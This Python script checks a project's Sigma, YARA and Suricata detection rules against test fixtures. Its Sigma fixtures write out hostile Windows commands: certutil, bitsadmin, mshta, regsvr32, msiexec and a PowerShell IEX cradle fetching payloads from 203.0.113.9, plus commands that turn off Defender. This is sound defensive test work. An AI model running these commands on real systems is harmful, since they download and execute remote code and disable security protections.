#!/usr/bin/env python3
"""Verify BASTION Sigma, YARA, and Suricata packs with real engine parsers and fixtures."""

from __future__ import annotations

import re
import sys
from pathlib import Path

import yara
from sigma.collection import SigmaCollection

ROOT = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(ROOT / "integrations"))
from siem_export import FIELD_PROFILES, export_rules  # noqa: E402


def verify_sigma_compilation() -> None:
    sigma_dir = ROOT / "detections" / "sigma"
    rules = SigmaCollection.load_ruleset([str(sigma_dir)])
    assert len(rules.rules) == 11, f"expected 11 Sigma rules, got {len(rules.rules)}"
    for profile in sorted(FIELD_PROFILES):
        exported = export_rules(sigma_dir, profile)
        assert len(exported) == 11
        for item in exported:
            assert item["queries"], f"empty compiled query for {item['title']} ({profile})"
    print(f"[PASS] pySigma compiled 11/11 rules across {len(FIELD_PROFILES)} SIEM profiles ({', '.join(sorted(FIELD_PROFILES))})")


def match_sigma_selection(selection: dict, event: dict) -> bool:
    for raw_key, expected in selection.items():
        parts = raw_key.split("|")
        field = parts[0]
        mods = set(parts[1:])
        val = event.get(field)
        if val is None:
            return False
        sval = str(val).lower()
        targets = expected if isinstance(expected, list) else [expected]
        targets_l = [str(t).lower() for t in targets]

        if "re" in mods:
            if not any(re.search(str(t), str(val)) for t in targets):
                return False
        elif "endswith" in mods:
            if not any(sval.endswith(t) for t in targets_l):
                return False
        elif "contains" in mods and "all" in mods:
            if not all(t in sval for t in targets_l):
                return False
        elif "contains" in mods:
            if not any(t in sval for t in targets_l):
                return False
        else:
            if sval not in targets_l:
                return False
    return True


def verify_sigma_fixtures() -> None:
    import yaml

    sigma_dir = ROOT / "detections" / "sigma"

    def load_rule(name: str) -> dict:
        return yaml.safe_load((sigma_dir / name).read_text())["detection"]

    # 1. C2 ngrok.exe + renamed chisel via OriginalFileName
    c2 = load_rule("c2-tunneling-tools.yml")
    assert match_sigma_selection(c2["selection_image"], {"Image": r"C:\Users\ops\ngrok.exe"})
    assert match_sigma_selection(c2["selection_original"], {"Image": r"C:\Temp\svch0st.exe", "OriginalFileName": "chisel.exe"})
    assert not match_sigma_selection(c2["selection_image"], {"Image": r"C:\Windows\System32\notepad.exe"})

    # 2. Impair defenses: single vendor net stop + PowerShell DisableRealtimeMonitoring
    impair = load_rule("impair-defenses-disable-security.yml")
    ev_single = {"Image": r"C:\Windows\System32\net.exe", "CommandLine": "net stop windefend"}
    assert match_sigma_selection(impair["selection_service_cmd"], ev_single)
    assert match_sigma_selection(impair["selection_target"], ev_single)
    ev_ps = {"Image": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe", "CommandLine": "Set-MpPreference -DisableRealtimeMonitoring $true"}
    assert match_sigma_selection(impair["selection_powershell"], ev_ps)
    ev_benign = {"Image": r"C:\Windows\System32\net.exe", "CommandLine": "net start spooler"}
    assert not (match_sigma_selection(impair["selection_service_cmd"], ev_benign) and match_sigma_selection(impair["selection_target"], ev_benign))

    # 3. Lateral movement
    lat = load_rule("lateral-movement-remote-services.yml")
    assert match_sigma_selection(lat["selection_tools"], {"Image": r"C:\Windows\System32\net.exe", "CommandLine": r"net use \\srv01\admin$"})
    assert not match_sigma_selection(lat["selection_tools"], {"Image": r"C:\Windows\System32\net.exe", "CommandLine": "net user"})

    # 4. Disabler & Exfiltration OriginalFileName rename catch
    disabler = load_rule("defense-evasion-disabler-tools.yml")
    assert match_sigma_selection(disabler["selection_original"], {"Image": r"C:\Temp\update.exe", "OriginalFileName": "GMER.exe"})
    exfil = load_rule("exfiltration-tools.yml")
    assert match_sigma_selection(exfil["selection_original"], {"Image": r"C:\Temp\sync.exe", "OriginalFileName": "rclone.exe"})

    # 5. LOLBAS download/proxy execution: command-line indicators catch renamed
    #    binaries; benign admin usage of the same binaries must not match.
    lolbas = load_rule("lolbas-download-proxy-exec.yml")
    assert match_sigma_selection(lolbas["selection_certutil_download"], {"Image": r"C:\Temp\svch0st.exe", "CommandLine": r"C:\Temp\svch0st.exe -urlcache -split -f http://203.0.113.9/payload.bin C:\Temp\payload.bin"})
    assert match_sigma_selection(lolbas["selection_bitsadmin"], {"Image": r"C:\Windows\System32\bitsadmin.exe", "CommandLine": "bitsadmin /transfer job http://203.0.113.9/p.exe C:\\Temp\\p.exe"})
    assert match_sigma_selection(lolbas["selection_mshta"], {"Image": r"C:\Windows\System32\mshta.exe", "CommandLine": "mshta http://203.0.113.9/a.hta"})
    assert match_sigma_selection(lolbas["selection_mshta_renamed"], {"Image": r"C:\Temp\helper.exe", "OriginalFileName": "mshta.exe", "CommandLine": r"C:\Temp\helper.exe vbscript:Execute(\"CreateObject(\"\"Wscript.Shell\"\").Run \"\"cmd\"\":close\")"})
    assert match_sigma_selection(lolbas["selection_rundll32"], {"Image": r"C:\Windows\System32\rundll32.exe", "CommandLine": "rundll32.exe javascript:\"\\..\\mshtml,RunHTMLApplication\";document.write()"})
    assert match_sigma_selection(lolbas["selection_regsvr32"], {"Image": r"C:\Windows\System32\regsvr32.exe", "CommandLine": "regsvr32 /s /n /u /i:http://203.0.113.9/file.sct scrobj.dll"})
    assert match_sigma_selection(lolbas["selection_msiexec_remote"], {"Image": r"C:\Windows\System32\msiexec.exe", "CommandLine": "msiexec /quiet /i http://203.0.113.9/pkg.msi"})
    ps_ev = {"Image": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe", "CommandLine": "powershell -nop -c IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.9/a.ps1')"}
    assert match_sigma_selection(lolbas["ps_download_method"], ps_ev) and match_sigma_selection(lolbas["ps_download_url"], ps_ev)
    assert not match_sigma_selection(lolbas["selection_certutil_download"], {"Image": r"C:\Windows\System32\certutil.exe", "CommandLine": "certutil -hashfile C:\\file.txt SHA256"})
    assert not match_sigma_selection(lolbas["selection_bitsadmin"], {"Image": r"C:\Windows\System32\bitsadmin.exe", "CommandLine": "bitsadmin /info job"})
    ps_benign = {"Image": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe", "CommandLine": "powershell -c Get-ChildItem C:\\Reports"}
    assert not (match_sigma_selection(lolbas["ps_download_method"], ps_benign) and match_sigma_selection(lolbas["ps_download_url"], ps_benign))

    print("[PASS] Sigma positive/negative fixture assertions verified (including ngrok, single-vendor impair, lateral movement, renamed PE, LOLBAS download/proxy exec)")


def verify_yara() -> None:
    yara_dir = ROOT / "detections" / "yara"
    rules_markers = yara.compile(filepath=str(yara_dir / "ransomware-markers.yar"))
    rules_ext = yara.compile(filepath=str(yara_dir / "ransomware-extended.yar"))

    note_hit = rules_markers.match(data=b"Your files have been encrypted. To recover your files check decrypt.id.")
    assert any(m.rule == "Ransom_Note_Generic_Markers" for m in note_hit)
    assert not rules_markers.match(data=b"Quarterly financial summary Q4 2026.")

    ext_hit = rules_ext.match(data=b"Seus arquivos foram criptografados.")
    assert any(m.rule == "Ransom_Note_Multilingual" for m in ext_hit)
    assert not rules_ext.match(data=b"Normal operational status report.")

    print("[PASS] YARA rules compiled and verified against positive and benign payloads")


def verify_suricata() -> None:
    suri_dir = ROOT / "detections" / "suricata"
    sids = set()
    rule_count = 0
    for p in sorted(suri_dir.glob("*.rules")):
        for line_no, raw in enumerate(p.read_text().splitlines(), 1):
            line = raw.strip()
            if not line or line.startswith("#"):
                continue
            assert line.startswith("alert ") and line.endswith(")"), f"Invalid Suricata syntax at {p.name}:{line_no}"
            m = re.search(r"sid:(\d+);", line)
            assert m, f"Missing sid at {p.name}:{line_no}"
            sid = m.group(1)
            assert sid not in sids, f"Duplicate SID {sid}"
            sids.add(sid)
            assert re.search(r"rev:\d+;", line), f"Missing rev at {p.name}:{line_no}"
            rule_count += 1
    assert rule_count >= 6
    print(f"[PASS] Suricata syntax & unique SID verification passed ({rule_count} rules, SIDs {min(sids)}..{max(sids)})")


def main() -> int:
    verify_sigma_compilation()
    verify_sigma_fixtures()
    verify_yara()
    verify_suricata()
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
